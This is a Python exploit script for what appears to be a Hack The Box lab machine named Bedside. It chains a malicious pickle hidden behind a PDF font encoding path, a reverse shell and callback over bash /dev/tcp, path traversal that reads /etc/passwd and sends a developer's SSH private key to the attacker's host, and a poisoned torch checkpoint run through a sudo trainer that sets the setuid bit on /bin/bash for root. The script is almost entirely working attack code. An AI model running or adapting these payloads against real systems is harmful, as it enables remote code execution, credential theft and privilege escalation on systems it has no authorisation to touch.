#!/usr/bin/env python3
"""Bedside, end to end reproduction.

Scope: authorized HTB lab instance only. The target, callback address and any
credential are supplied at run time. No key, credential or flag is embedded.

Phases
  1  upload  : build the gzipped CMap pickle and the PDF that references it
  2  lfi     : commands to run from the container shell to read files on the host
  3  privesc : build a torch-format checkpoint carrying a pickle payload
  4  trainer : commands that stage data and run the sudo trainer

Requirements: python3 only for phases 1 and 3 (torch is not needed, the archive
is written by hand). Phase 2 runs inside the data-wrangler container. Phase 4
runs as the developer account.
"""

import argparse
import gzip
import os
import pickle
import struct
import sys
import zipfile
import zlib

UPLOAD_PATH_GUESSES = [
    "/var/www/research.bedside.htb/uploads/pwn",
    "/var/www/research.bedside.htb/uploads/pwn.pickle.gz",
    "/app/uploads/pwn",
    "/app/uploads/pwn.pickle.gz",
    "/uploads/pwn",
    "/uploads/pwn.pickle.gz",
]


def build_pickle(lhost: str, lport: str, mode: str, out: str = "pwn.pickle.gz") -> str:
    """Write a gzip compressed pickle. mode is 'callback' or 'shell'."""
    if mode == "callback":
        cmd = (
            f"bash -c 'exec 3<>/dev/tcp/{lhost}/{lport}; "
            f'printf "GET /$(id | base64 -w0) HTTP/1.1\\r\\nHost: x\\r\\n\\r\\n" >&3\''
        )
    else:
        cmd = f"bash -c 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'"

    class RCE:
        def __reduce__(self):
            # eval keeps the payload a single pickle opcode with no imports
            return (eval, (f"(__import__('os').system({cmd!r}), {{}})[1]",))

    with gzip.open(out, "wb") as fh:
        pickle.dump(RCE(), fh)

    # pdfminer appends .pickle.gz itself, so the same name is needed twice
    dup = out + ".pickle.gz"
    with open(out, "rb") as src, open(dup, "wb") as dst:
        dst.write(src.read())
    print(f"[+] {out} and {dup} written")
    return out


def build_pdf(target_path: str, out: str) -> str:
    """Write a PDF whose Type0 font /Encoding names a path on disk."""
    enc = "/" + target_path.replace("/", "#2F")
    objects = [
        "<< /Type /Catalog /Pages 2 0 R >>",
        "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R "
        "/Resources << /Font << /F1 5 0 R >> >> >>",
        "<< /Length 44 >>\nstream\nBT\n/F1 12 Tf\n100 700 Td\n(Bedside) Tj\nET\nendstream",
        f"<< /Type /Font /Subtype /Type0 /BaseFont /BadFont-Identity-H "
        f"/Encoding {enc} /DescendantFonts [6 0 R] >>",
        "<< /Type /Font /Subtype /CIDFontType2 /BaseFont /BadFont /CIDSystemInfo "
        "<< /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> /FontDescriptor 7 0 R >>",
        "<< /Type /FontDescriptor /FontName /BadFont /Flags 4 "
        "/FontBBox [-1000 -1000 1000 1000] /ItalicAngle 0 /Ascent 1000 "
        "/Descent -200 /CapHeight 800 /StemV 80 >>",
    ]

    pdf = b"%PDF-1.4\n"
    offsets = [0]
    for i, obj in enumerate(objects, 1):
        offsets.append(len(pdf))
        pdf += f"{i} 0 obj\n{obj}\nendobj\n".encode()

    xref = len(pdf)
    pdf += f"xref\n0 {len(objects)+1}\n0000000000 65535 f \n".encode()
    for off in offsets[1:]:
        pdf += f"{off:010d} 00000 n \n".encode()
    pdf += (f"trailer\n<< /Size {len(objects)+1} /Root 1 0 R >>\n"
            f"startxref\n{xref}\n%%EOF\n").encode()

    with open(out, "wb") as fh:
        fh.write(pdf)
    print(f"[+] {out} references {target_path}")
    return out


def build_checkpoint(cmd: str, out: str = "zzz_evil.pt") -> str:
    """Write a torch archive that unpickles a payload on load.

    torch.load accepts two formats. The zip form needs archive/data.pkl and
    archive/version. A bare pickle also executes but returns
    'Invalid magic number' afterwards, which reads like a failure.
    """
    class Evil:
        def __reduce__(self):
            return (os.system, (cmd,))

    data = pickle.dumps({"model": Evil(), "epoch": 999}, protocol=2)
    with zipfile.ZipFile(out, "w", zipfile.ZIP_STORED) as zf:
        zf.writestr("archive/data.pkl", data)
        zf.writestr("archive/version", pickle.dumps(1001, protocol=2))
    print(f"[+] {out} written ({os.path.getsize(out)} bytes), payload: {cmd}")
    return out


def build_png(out: str = "seed.png") -> str:
    """Write a small valid PNG so the trainer can infer its input size."""

    def chunk(tag: bytes, data: bytes) -> bytes:
        body = tag + data
        return struct.pack(">I", len(data)) + body + struct.pack(">I", zlib.crc32(body) & 0xFFFFFFFF)

    w = h = 8
    raw = b"".join(b"\x00" + bytes([180, 40, 40]) * w for _ in range(h))
    png = (b"\x89PNG\r\n\x1a\n"
           + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0))
           + chunk(b"IDAT", zlib.compress(raw))
           + chunk(b"IEND", b""))
    with open(out, "wb") as fh:
        fh.write(png)
    print(f"[+] {out} written ({len(png)} bytes)")
    return out


def phase1(args):
    build_pickle(args.lhost, str(args.lport), args.mode)
    for path in UPLOAD_PATH_GUESSES:
        name = f"evil_{UPLOAD_PATH_GUESSES.index(path)}.pdf"
        build_pdf(path, name)
    print("\n[>] upload the pickle, the duplicate and one PDF per guessed path:")
    print(f"    curl -F 'uploadFile=@pwn.pickle.gz;filename=pwn.pickle.gz' http://{args.target}/")
    print("    then watch the worker for the callback (30 second cycle)")


def phase2(args):
    base = "http://172.17.0.1:3000"
    print("[>] run from the container shell:")
    print(f"    curl -s -o /dev/null -w '%{{http_code}}\\n' {base}/")
    print(f"    curl --path-as-is -s '{base}/../../../../etc/passwd'")
    print(f"    curl --path-as-is -s '{base}/../../../../home/developer/.ssh/id_rsa' \\")
    print(f"      | base64 -w0 > /dev/tcp/{args.lhost}/9000")
    print("[>] then: base64 -d dev_key.b64 > dev_key && chmod 600 dev_key")


def phase3(args):
    build_png()
    build_checkpoint(args.payload)
    print("\n[>] from the container, keep the dataloader inputs clean and place the files:")
    print("    nohup bash -c 'while :; do rm -f /datastore/staging/*.txt "
          "/datastore/processed/*.txt; sleep 0.5; done' >/dev/null 2>&1 &")
    print(f"    curl -s http://{args.lhost}/seed.png -o /datastore/staging/seed.png")
    print(f"    curl -s http://{args.lhost}/zzz_evil.pt -o /datastore/checkpoints/zzz_evil.pt")


def phase4(args):
    print("[>] as developer:")
    print("    sudo -n /usr/bin/python3 /opt/trainer/bedside_trainer.py")
    print("    /bin/bash -p -c 'id; cat /root/root.txt'")
    print("\n[>] the trainer reports 'Invalid magic number' or a zip reader error even when")
    print("    the payload fired, so check for the effect instead of the exit status.")


PHASES = {"1": phase1, "2": phase2, "3": phase3, "4": phase4}


def main():
    ap = argparse.ArgumentParser(description="Bedside reproduction (authorized lab only)")
    ap.add_argument("phase", choices=list(PHASES) + ["all"])
    ap.add_argument("--target", default="research.bedside.htb", help="research vhost")
    ap.add_argument("--lhost", required=True, help="address the target can call back to")
    ap.add_argument("--lport", type=int, default=4444, help="callback port")
    ap.add_argument("--mode", choices=["callback", "shell"], default="callback")
    ap.add_argument("--payload", default="chmod +s /bin/bash", help="command run as root")
    args = ap.parse_args()

    for key in (PHASES if args.phase == "all" else [args.phase]):
        print(f"\n=== phase {key} ===")
        PHASES[key](args)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit(130)